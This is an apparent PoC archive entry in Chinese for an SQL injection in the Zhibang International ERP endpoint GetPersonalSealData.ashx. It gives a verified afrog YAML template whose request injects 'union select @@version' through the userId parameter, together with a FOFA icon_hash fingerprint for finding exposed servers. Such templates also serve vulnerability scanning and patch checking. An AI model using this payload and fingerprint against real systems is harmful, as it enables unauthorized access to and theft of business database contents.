---
title: 'zbintel-erp-getpersonalsealdata-sqli: 智邦国际ERP-GetPersonalSealData.ashx存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: zbintel-erp-getpersonalsealdata-sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zbintel-erp-getpersonalsealdata-sqli.yaml
biupoc_url: https://poc.biu.life/ti/hIv7o7HztVVlE7ckifeP80fyq5gK_3ZFDnNM6z9WSbsh_7r3NTrGLDji0NmILCv0_e0IpM9iS0pGseHAsqOWxq9BkMNg7F2PhgRt9tPx_DMS-V6TqvibutH7uRY4Cr21zRK93KgWX8Busjqj0OU0fcCl9zwlcVw
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E9%82%A6%E5%9B%BD%E9%99%85ERP/%E6%99%BA%E9%82%A6%E5%9B%BD%E9%99%85ERP-GetPersonalSealData.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2432933.html
- https://cn-sec.com/archives/2794884.html
- https://cn-sec.com/archives/2382928.html
- https://www.ddpoc.com/DVB-2024-5879.html
- https://github.com/Sec-Fork/POC-20240918
- https://github.com/zjr-g/wy876_POC
---

# zbintel-erp-getpersonalsealdata-sqli: 智邦国际ERP-GetPersonalSealData.ashx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hIv7o7HztVVlE7ckifeP80fyq5gK_3ZFDnNM6z9WSbsh_7r3NTrGLDji0NmILCv0_e0IpM9iS0pGseHAsqOWxq9BkMNg7F2PhgRt9tPx_DMS-V6TqvibutH7uRY4Cr21zRK93KgWX8Busjqj0OU0fcCl9zwlcVw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zbintel-erp-getpersonalsealdata-sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

智邦国际ERP系统GetPersonalSealData.ashx接口处存在sql注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。FOFA：icon_hash="-682445886"

## PoC

```yaml
id: zbintel-erp-getpersonalsealdata-sqli

info:
  name: 智邦国际ERP-GetPersonalSealData.ashx存在SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    智邦国际ERP系统GetPersonalSealData.ashx接口处存在sql注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。
    FOFA：icon_hash="-682445886"
  reference:
    - https://cn-sec.com/archives/2794884.html
  tags: zbintel,erp,sqli
  created: 2025/03/26

rules:
  r0:
    request:
      method: GET
      path: /SYSN/json/pcclient/GetPersonalSealData.ashx?imageDate=1&userId=-1%20union%20select%20@@version--
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"Microsoft SQL Server") && 
      response.body.ibcontains(b'"SealData":') &&
      response.body.ibcontains(b'"Image":')
expression: r0()
```

独立文件：[`pocs/2025/2025_zbintel-erp-getpersonalsealdata-sqli-智邦国际erp-getpersonalsealdata-ashx存在sql注入漏洞.yaml`](../../pocs/2025/2025_zbintel-erp-getpersonalsealdata-sqli-智邦国际erp-getpersonalsealdata-ashx存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zbintel-erp-getpersonalsealdata-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E9%82%A6%E5%9B%BD%E9%99%85ERP/%E6%99%BA%E9%82%A6%E5%9B%BD%E9%99%85ERP-GetPersonalSealData.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2432933.html
- https://cn-sec.com/archives/2794884.html
- https://cn-sec.com/archives/2382928.html
- https://www.ddpoc.com/DVB-2024-5879.html
- https://github.com/Sec-Fork/POC-20240918
- https://github.com/zjr-g/wy876_POC
